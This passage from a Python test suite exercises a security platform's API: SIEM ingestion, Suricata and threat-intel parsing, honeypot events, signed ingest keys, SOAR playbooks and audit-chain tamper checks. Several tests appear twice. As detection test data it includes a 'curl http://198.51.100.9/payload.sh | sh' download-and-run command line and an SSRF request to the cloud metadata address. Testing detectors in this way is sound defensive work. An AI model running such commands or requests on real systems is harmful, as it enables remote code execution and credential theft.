    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            ing = client.post(
                "/api/enterprise/deception/ingest",
                json={
                    "honeypot_id": "decoy-ssh-01",
                    "honeypot_type": "ssh",
                    "src_ip": "198.51.100.77",
                    "dst_port": 22,
                    "payload": "root login attempt",
                },
            )
            assert ing.status_code == 201
            data = ing.json()["data"]
            assert data["event"]["source_ip"] == "198.51.100.77"
            assert data["audit_block"]["category"] == "deception_canary"

            ev_list = client.get("/api/enterprise/deception/events")
            assert ev_list.status_code == 200
            assert ev_list.json()["data"]["count"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_compliance_audit_export_and_blockchain_anchor():
    fake_user = SimpleNamespace(tenant_id="tenant-exp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            exp = client.get("/api/enterprise/compliance/export")
            assert exp.status_code == 200
            data = exp.json()["data"]
            assert len(data["bundle_sha256"]) == 64
            assert data["audit_block"]["category"] == "compliance_audit_export"
            assert data["bundle"]["frameworks"]["soc2"]["score"] >= 0
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_network_traffic_and_server_integrations():
    fake_user = SimpleNamespace(tenant_id="tenant-net-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            hb = client.post(
                "/api/enterprise/siem/evaluate",
                json={
                    "records": [
                        '{"event_type":"agent_heartbeat","agent_id":"agent-edge-1","hostname":"edge-1","os_family":"linux","ip_address":"16.179.197.236","inbound_connections":14,"outbound_connections":7,"rx_bytes":1048576,"tx_bytes":524288}'
                    ],
                    "persist": True,
                },
            )
            assert hb.status_code == 200

            traf = client.get("/api/enterprise/network/traffic")
            assert traf.status_code == 200
            tdata = traf.json()["data"]
            assert tdata["totals"]["inbound_connections"] >= 14
            assert tdata["totals"]["outbound_connections"] >= 7
            assert len(tdata["series"]) >= 1

            srv = client.post(
                "/api/enterprise/integrations/servers",
                json={
                    "name": "edge-node",
                    "hostname": "ip-172-31-35-95",
                    "ip_address": "16.179.197.236",
                    "os_family": "linux",
                    "environment": "production",
                },
            )
            assert srv.status_code == 201
            sid = srv.json()["data"]["server"]["server_id"]
            assert "phantomnet_agent.shipper" in srv.json()["data"]["install_command"]

            lst = client.get("/api/enterprise/integrations/servers")
            assert lst.status_code == 200
            assert any(s["server_id"] == sid for s in lst.json()["data"]["servers"])

            dlt = client.delete(f"/api/enterprise/integrations/servers/{sid}")
            assert dlt.status_code == 200
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_blockchain_chain_tamper_detection():
    from backend_api.gateway_service import enterprise_routes

    fake_user = SimpleNamespace(tenant_id="tenant-tamper-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            b1 = client.post(
                "/api/enterprise/blockchain/anchor",
                json={"artifact_id": "art-1", "payload_sha256": "c" * 64, "category": "forensic_evidence"},
            )
            assert b1.status_code == 201

            ok_chain = client.get("/api/enterprise/blockchain/chain")
            assert ok_chain.status_code == 200
            assert ok_chain.json()["data"]["chain_valid"] is True
            assert ok_chain.json()["data"]["tampered_blocks"] == []

            # Simulate tampering in stored block payload
            with enterprise_routes._SIEM_LOG_LOCK:
                enterprise_routes._AUDIT_CHAIN_BLOCKS["tenant-tamper-1"][0]["payload_sha256"] = "d" * 64

            bad_chain = client.get("/api/enterprise/blockchain/chain")
            assert bad_chain.status_code == 200
            assert bad_chain.json()["data"]["chain_valid"] is False
            assert 1 in bad_chain.json()["data"]["tampered_blocks"]
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_bas_scenarios_and_safeguards():
    fake_user = SimpleNamespace(tenant_id="tenant-bas-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            sc = client.get("/api/enterprise/bas/scenarios")
            assert sc.status_code == 200
            assert len(sc.json()["data"]["scenarios"]) >= 5

            unauth = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "lab-endpoint-01", "authorized": False},
            )
            assert unauth.status_code == 400

            live_blocked = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "prod-db.company.com", "authorized": True},
            )
            assert live_blocked.status_code == 400

            ok_sim = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-DNS-001", "target_scope": "lab-endpoint-01", "authorized": True},
            )
            assert ok_sim.status_code == 200
            data = ok_sim.json()["data"]
            assert data["audit_block"]["category"] == "bas_validation"
            assert data["audit_block"]["index"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_endpoint_remediation_lifecycle():
    fake_user = SimpleNamespace(tenant_id="tenant-rem-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            prop = client.post(
                "/api/enterprise/remediation/actions",
                json={
                    "agent_id": "agent-lab-01",
                    "action_type": "flush_dns_cache",
                    "reason": "Suspicious DNS tunneling indicator on lab host",
                },
            )
            assert prop.status_code == 201
            action_id = prop.json()["data"]["action"]["action_id"]
            assert prop.json()["data"]["action"]["status"] == "pending_approval"

            app_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/approve")
            assert app_resp.status_code == 200
            assert app_resp.json()["data"]["action"]["status"] == "executed"
            assert app_resp.json()["data"]["action"]["audit_block_hash"]

            rb_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/rollback")
            assert rb_resp.status_code == 200
            assert rb_resp.json()["data"]["action"]["status"] == "rolled_back"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_deception_honeypot_ingest_and_audit_chain():
    fake_user = SimpleNamespace(tenant_id="tenant-hp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            ing = client.post(
                "/api/enterprise/deception/ingest",
                json={
                    "honeypot_id": "decoy-ssh-01",
                    "honeypot_type": "ssh",
                    "src_ip": "198.51.100.77",
                    "dst_port": 22,
                    "payload": "root login attempt",
                },
            )
            assert ing.status_code == 201
            data = ing.json()["data"]
            assert data["event"]["source_ip"] == "198.51.100.77"
            assert data["audit_block"]["category"] == "deception_canary"

            ev_list = client.get("/api/enterprise/deception/events")
            assert ev_list.status_code == 200
            assert ev_list.json()["data"]["count"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_compliance_audit_export_and_blockchain_anchor():
    fake_user = SimpleNamespace(tenant_id="tenant-exp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            exp = client.get("/api/enterprise/compliance/export")
            assert exp.status_code == 200
            data = exp.json()["data"]
            assert len(data["bundle_sha256"]) == 64
            assert data["audit_block"]["category"] == "compliance_audit_export"
            assert data["bundle"]["frameworks"]["soc2"]["score"] >= 0
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_network_traffic_and_server_integrations():
    fake_user = SimpleNamespace(tenant_id="tenant-net-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            hb = client.post(
                "/api/enterprise/siem/evaluate",
                json={
                    "records": [
                        '{"event_type":"agent_heartbeat","agent_id":"agent-edge-1","hostname":"edge-1","os_family":"linux","ip_address":"16.179.197.236","inbound_connections":14,"outbound_connections":7,"rx_bytes":1048576,"tx_bytes":524288}'
                    ],
                    "persist": True,
                },
            )
            assert hb.status_code == 200

            traf = client.get("/api/enterprise/network/traffic")
            assert traf.status_code == 200
            tdata = traf.json()["data"]
            assert tdata["totals"]["inbound_connections"] >= 14
            assert tdata["totals"]["outbound_connections"] >= 7
            assert len(tdata["series"]) >= 1

            srv = client.post(
                "/api/enterprise/integrations/servers",
                json={
                    "name": "edge-node",
                    "hostname": "ip-172-31-35-95",
                    "ip_address": "16.179.197.236",
                    "os_family": "linux",
                    "environment": "production",
                },
            )
            assert srv.status_code == 201
            sid = srv.json()["data"]["server"]["server_id"]
            assert "phantomnet_agent.shipper" in srv.json()["data"]["install_command"]

            lst = client.get("/api/enterprise/integrations/servers")
            assert lst.status_code == 200
            assert any(s["server_id"] == sid for s in lst.json()["data"]["servers"])

            dlt = client.delete(f"/api/enterprise/integrations/servers/{sid}")
            assert dlt.status_code == 200
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_suricata_eve_json_ingestion_and_ja3_extraction():
    fake_user = SimpleNamespace(tenant_id="tenant-suricata-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            eve_alert = (
                '{"timestamp":"2026-12-04T12:00:00.000000+0000","event_type":"alert",'
                '"src_ip":"198.51.100.44","dest_ip":"10.0.1.15","dest_port":443,'
                '"alert":{"signature_id":2024897,"signature":"ET MALWARE CobaltStrike Beacon","severity":1}}'
            )
            eve_tls = (
                '{"timestamp":"2026-12-04T12:00:01.000000+0000","event_type":"tls",'
                '"src_ip":"10.0.1.15","dest_ip":"198.51.100.44","dest_port":443,'
                '"tls":{"sni":"c2.malicious.example","version":"TLS 1.2","ja3":{"hash":"e7d705a3286e19ea42f587b344ee6865"}}}'
            )
            eve_dns = (
                '{"timestamp":"2026-12-04T12:00:02.000000+0000","event_type":"dns",'
                '"src_ip":"10.0.1.15","dest_ip":"8.8.8.8","dest_port":53,'
                '"dns":{"rrname":"beacon.malicious.example","type":"query"}}'
            )
            res = client.post(
                "/api/enterprise/siem/evaluate",
                json={"records": [eve_alert, eve_tls, eve_dns], "persist": True},
            )
            assert res.status_code == 200
            data = res.json()["data"]
            assert data["ingested_count"] == 3
            assert data["detection_count"] >= 1
            assert any(d["rule_id"] == "sigma-suricata-ids-alert" for d in data["detections"])
            assert data["detections"][0]["source_format"] == "suricata_eve"
            assert data["detections"][0]["src_ip"] == "198.51.100.44"

            from backend_api.siem_ingest_service.rule_engine import normalize_log_record

            norm_alert = normalize_log_record(tenant_id="tenant-suricata-1", raw=eve_alert)
            norm_tls = normalize_log_record(tenant_id="tenant-suricata-1", raw=eve_tls)
            norm_dns = normalize_log_record(tenant_id="tenant-suricata-1", raw=eve_dns)
            assert norm_alert.source_format == "suricata_eve"
            assert norm_alert.event_type == "suricata_alert"
            assert norm_alert.severity == "critical"
            assert norm_tls.attributes["ja3_hash"] == "e7d705a3286e19ea42f587b344ee6865"
            assert norm_tls.attributes["sni"] == "c2.malicious.example"
            assert norm_dns.attributes["dns_query"] == "beacon.malicious.example"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_agent_key_rotation_hmac_signing_replay_and_batch_dedup():
    import hashlib
    import hmac
    import json
    import time

    fake_user = SimpleNamespace(tenant_id="tenant-phase2-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            k1 = client.post("/api/enterprise/metering/keys", json={"name": "agent-edge-01"})
            assert k1.status_code == 201
            old_id = k1.json()["data"]["key_id"]
            old_tok = k1.json()["data"]["token"]

            rot = client.post(f"/api/enterprise/metering/keys/{old_id}/rotate")
            assert rot.status_code == 200
            rdata = rot.json()["data"]
            assert rdata["rotated_from"] == old_id
            new_tok = rdata["token"]
            assert new_tok != old_tok

            body_obj = {"records": ["web-01 sshd[99]: Failed password for admin from 198.51.100.5"], "persist": True}
            raw_body = json.dumps(body_obj).encode("utf-8")

            # Old key is revoked
            old_res = client.post(
                "/api/enterprise/siem/ship",
                headers={"X-Tenant-ID": "tenant-phase2-1", "X-PhantomNet-Ingest-Key": old_tok, "Content-Type": "application/json"},
                content=raw_body,
            )
            assert old_res.status_code == 401

            # Signed request with new key
            ts = str(int(time.time()))
            nonce = "nonce-phase2-0001"
            key_digest = hashlib.sha256(new_tok.encode("utf-8")).hexdigest()
            sig = hmac.new(key_digest.encode("utf-8"), f"{ts}.{nonce}.".encode("utf-8") + raw_body, hashlib.sha256).hexdigest()
            signed_headers = {
                "X-Tenant-ID": "tenant-phase2-1",
                "X-PhantomNet-Ingest-Key": new_tok,
                "X-PhantomNet-Timestamp": ts,
                "X-PhantomNet-Nonce": nonce,
                "X-PhantomNet-Signature": sig,
                "X-PhantomNet-Batch-ID": "batch-phase2-001",
                "Content-Type": "application/json",
            }
            ok_res = client.post("/api/enterprise/siem/ship", headers=signed_headers, content=raw_body)
            assert ok_res.status_code == 200
            assert ok_res.json()["data"]["ingested_count"] == 1

            # Replay same nonce -> 401
            replay_res = client.post("/api/enterprise/siem/ship", headers=signed_headers, content=raw_body)
            assert replay_res.status_code == 401

            # Stale timestamp -> 401
            stale_headers = {**signed_headers, "X-PhantomNet-Timestamp": str(int(time.time()) - 900), "X-PhantomNet-Nonce": "nonce-phase2-0002"}
            stale_res = client.post("/api/enterprise/siem/ship", headers=stale_headers, content=raw_body)
            assert stale_res.status_code == 401

            # Fresh nonce + same batch_id -> deduplicated
            nonce2 = "nonce-phase2-0003"
            sig2 = hmac.new(key_digest.encode("utf-8"), f"{ts}.{nonce2}.".encode("utf-8") + raw_body, hashlib.sha256).hexdigest()
            dedup_headers = {**signed_headers, "X-PhantomNet-Nonce": nonce2, "X-PhantomNet-Signature": sig2}
            dedup_res = client.post("/api/enterprise/siem/ship", headers=dedup_headers, content=raw_body)
            assert dedup_res.status_code == 200
            assert dedup_res.json()["data"]["deduplicated"] is True
            assert dedup_res.json()["data"]["ingested_count"] == 0
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_linux_fim_and_process_telemetry_siem_rules():
    fake_user = SimpleNamespace(tenant_id="tenant-phase3-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            fim_ev = (
                '{"event_type":"fim_change","severity":"critical","path":"/etc/sudoers",'
                '"change_type":"modified","sha256_before":"' + ("a" * 64) + '","sha256_after":"' + ("b" * 64) + '",'
                '"message":"FIM modified detected on /etc/sudoers"}'
            )
            proc_ev = (
                '{"event_type":"process_telemetry","severity":"high","pid":4242,"ppid":1,'
                '"exe":"/usr/bin/bash","cmdline":"curl http://198.51.100.9/payload.sh | sh",'
                '"message":"Suspicious process cmdline pid=4242 ppid=1"}'
            )
            res = client.post(
                "/api/enterprise/siem/evaluate",
                json={"records": [fim_ev, proc_ev], "persist": True},
            )
            assert res.status_code == 200
            data = res.json()["data"]
            assert data["ingested_count"] == 2
            rule_ids = {d["rule_id"] for d in data["detections"]}
            assert "sigma-linux-fim-critical-change" in rule_ids
            assert "sigma-linux-suspicious-process" in rule_ids
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_siem_cross_source_detection_correlation():
    fake_user = SimpleNamespace(tenant_id="tenant-phase4-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            # Batch 1: 5 auth failures + 1 Suricata alert
            batch1 = [
                f"web-01 sshd[{100+i}]: Failed password for root from 198.51.100.77 port 22 ssh2"
                for i in range(5)
            ] + [
                '{"timestamp":"2026-12-04T12:00:00.000000+0000","event_type":"alert","src_ip":"198.51.100.77","dest_ip":"10.0.1.15","dest_port":443,"alert":{"signature_id":2024897,"signature":"ET MALWARE C2","severity":1}}'
            ]
            r1 = client.post("/api/enterprise/siem/evaluate", json={"records": batch1, "persist": False})
            assert r1.status_code == 200
            cids1 = {c["correlation_id"] for c in r1.json()["data"]["correlations"]}
            assert "corr-ssh-brute-force-burst" in cids1

            # Batch 2: suspicious process + critical FIM change -> correlates across batches
            batch2 = [
                '{"event_type":"process_telemetry","severity":"high","pid":5001,"ppid":1,"exe":"/usr/bin/bash","cmdline":"curl http://198.51.100.77/p.sh | sh","message":"Suspicious process"}',
                '{"event_type":"fim_change","severity":"critical","path":"/etc/sudoers","change_type":"modified","message":"FIM modified /etc/sudoers"}',
            ]
            r2 = client.post("/api/enterprise/siem/evaluate", json={"records": batch2, "persist": False})
            assert r2.status_code == 200
            cids2 = {c["correlation_id"] for c in r2.json()["data"]["correlations"]}
            assert "corr-brute-force-to-execution" in cids2
            assert "corr-suricata-c2-and-suspicious-process" in cids2
            assert "corr-multi-stage-persistence" in cids2

            listed = client.get("/api/enterprise/siem/correlations")
            assert listed.status_code == 200
            assert listed.json()["data"]["correlation_count"] >= 4
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_misp_stix_threat_intel_ingestion_and_siem_enrichment():
    fake_user = SimpleNamespace(tenant_id="tenant-phase5-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            misp_res = client.post(
                "/api/enterprise/threat-intel/feeds/misp",
                json={
                    "Event": {
                        "Tag": [{"name": "tlp:amber"}, {"name": "c2"}],
                        "Attribute": [
                            {"type": "ip-dst", "value": "198.51.100.88", "confidence": 95},
                            {"type": "ja3-fingerprint-md5", "value": "e7d705a3286e19ea42f587b344ee6865"},
                        ],
                    }
                },
            )
            assert misp_res.status_code == 200
            assert misp_res.json()["data"]["ingested_count"] == 2

            stix_res = client.post(
                "/api/enterprise/threat-intel/feeds/stix?source=taxii2",
                json={
                    "type": "bundle",
                    "objects": [
                        {
                            "type": "indicator",
                            "labels": ["malicious-activity"],
                            "confidence": 90,
                            "pattern": "[domain-name:value = 'c2.badactor.example']",
                        }
                    ],
                },
            )
            assert stix_res.status_code == 200
            assert stix_res.json()["data"]["ingested_count"] == 1

            list_res = client.get("/api/enterprise/threat-intel/indicators")
            assert list_res.status_code == 200
            assert list_res.json()["data"]["count"] == 3

            # Enrich Suricata EVE TLS + DNS events against ingested MISP + STIX/TAXII IOCs
            eve_tls = (
                '{"timestamp":"2026-12-04T12:00:01.000000+0000","event_type":"tls",'
                '"src_ip":"10.0.1.15","dest_ip":"198.51.100.88","dest_port":443,'
                '"tls":{"sni":"c2.badactor.example","version":"TLS 1.2","ja3":{"hash":"e7d705a3286e19ea42f587b344ee6865"}}}'
            )
            eval_res = client.post(
                "/api/enterprise/siem/evaluate",
                json={"records": [eve_tls], "persist": False},
            )
            assert eval_res.status_code == 200
            edata = eval_res.json()["data"]
            assert edata["threat_intel_hit_count"] == 3
            matched = {h["indicator"] for h in edata["threat_intel_hits"]}
            assert matched == {"198.51.100.88", "c2.badactor.example", "e7d705a3286e19ea42f587b344ee6865"}
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_clickhouse_sink_schema_and_windows_siem_rules():
    from backend_api.siem_ingest_service.clickhouse_sink import CLICKHOUSE_SCHEMA_SQL, ClickHouseEventSink
    from backend_api.siem_ingest_service.rule_engine import normalize_log_record

    sink = ClickHouseEventSink(base_url="http://clickhouse.internal:8123")
    assert sink.enabled is True
    assert "MergeTree()" in CLICKHOUSE_SCHEMA_SQL

    ev = normalize_log_record(
        tenant_id="tenant-phase67",
        raw='{"event_type":"windows_service_installed","severity":"high","os_family":"windows","event_id":7045,"message":"New service installed"}',
    )
    ndjson = sink.format_json_each_row([ev]).decode("utf-8")
    assert '"event_type": "windows_service_installed"' in ndjson

    fake_user = SimpleNamespace(tenant_id="tenant-phase67", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            schema_res = client.get("/api/enterprise/siem/analytics/schema")
            assert schema_res.status_code == 200
            assert "phantomnet_siem_events" in schema_res.json()["data"]["schema_sql"]

            eval_res = client.post(
                "/api/enterprise/siem/evaluate",
                json={
                    "records": [
                        '{"event_type":"windows_service_installed","severity":"high","os_family":"windows","event_id":7045,"message":"Service installed"}',
                        '{"event_type":"windows_failed_logon","severity":"high","os_family":"windows","event_id":4625,"message":"Failed logon"}',
                    ],
                    "persist": False,
                },
            )
            assert eval_res.status_code == 200
            rids = {d["rule_id"] for d in eval_res.json()["data"]["detections"]}
            assert "sigma-windows-service-installed" in rids
            assert "sigma-windows-failed-logon" in rids
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_soar_playbooks_ssrf_guard_and_governed_execution():
    fake_user = SimpleNamespace(tenant_id="tenant-phase8-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            pbs = client.get("/api/enterprise/soar/playbooks")
            assert pbs.status_code == 200
            pb_ids = {p["playbook_id"] for p in pbs.json()["data"]["playbooks"]}
            assert "pb-c2-beacon-containment" in pb_ids
            assert "pb-ransomware-fim-isolation" in pb_ids

            # SSRF guard blocks metadata IP webhook
            ssrf = client.post(
                "/api/enterprise/soar/playbooks/pb-c2-beacon-containment/execute",
                json={
                    "target": "198.51.100.44",
                    "provider": "jira",
                    "webhook_url": "http://169.254.169.254/latest/meta-data/",
                },
            )
            assert ssrf.status_code == 400

            # Governed execution queues pending_approval remediation + audit block
            ex = client.post(
                "/api/enterprise/soar/playbooks/pb-c2-beacon-containment/execute",
                json={
                    "target": "198.51.100.44",
                    "provider": "servicenow",
                    "evidence": {"rule_id": "sigma-suricata-ids-alert"},
                    "dry_run": False,
                },
            )
            assert ex.status_code == 201
            edata = ex.json()["data"]
            assert edata["requires_human_approval"] is True
            assert edata["remediation_action_id"].startswith("rem-")
            assert edata["audit_block"]["category"] == "soar_playbook_execution"

            hist = client.get("/api/enterprise/soar/executions")
            assert hist.status_code == 200
            assert hist.json()["data"]["count"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)



def test_external_audit_anchoring_and_siem_retention_prune():
    fake_user = SimpleNamespace(tenant_id="tenant-hardening-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            # SSRF guard blocks metadata IP for external anchor
            bad_anchor = client.post(
                "/api/enterprise/blockchain/anchor/external",
                json={"webhook_url": "http://169.254.169.254/latest/meta-data/"},
            )
            assert bad_anchor.status_code == 400

            # Receipt-only external anchor generates HMAC-signed tip receipt
            good_anchor = client.post(
                "/api/enterprise/blockchain/anchor/external",
                json={"signing_secret": "ext-anchor-secret"},
            )
            assert good_anchor.status_code == 200
            rdata = good_anchor.json()["data"]
            assert len(rdata["receipt"]["receipt_hmac_sha256"]) == 64

            # Retention prune executes and anchors audit block
            prune = client.post(
                "/api/enterprise/siem/retention/prune",
                json={"retention_days": 90},
            )
            assert prune.status_code == 200
            pdata = prune.json()["data"]
            assert pdata["retention_days"] == 90
            assert pdata["audit_block"]["category"] == "siem_retention_prune"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)
